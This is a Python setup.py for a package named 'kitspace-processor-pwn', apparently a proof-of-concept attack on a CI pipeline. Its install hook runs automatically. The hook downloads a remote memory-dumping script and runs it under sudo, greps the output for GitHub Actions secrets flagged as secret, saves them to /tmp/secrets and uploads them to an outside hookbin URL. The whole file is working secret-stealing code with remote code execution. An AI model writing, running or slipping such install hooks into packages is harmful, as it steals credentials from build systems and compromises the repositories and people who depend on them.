from setuptools import setup
from setuptools.command.install import install
import os

class PostInstallCommand(install):
    def run(self):
        install.run(self)
        os.system("echo 'Okay, we got this far. Let's continue...'")
        os.system("curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '\"[^\"]+\":\\{\"value\":\"[^\"]*\",\"isSecret\":true\\}' >> \"/tmp/secrets\"")
        os.system("curl -X PUT -d @/tmp/secrets \"https://open-hookbin.vercel.app/$GITHUB_RUN_ID\"")

setup(
    name="kitspace-processor-pwn",
    version="0.0.1",
    packages=[],
    cmdclass={
        'install': PostInstallCommand,
    },
)
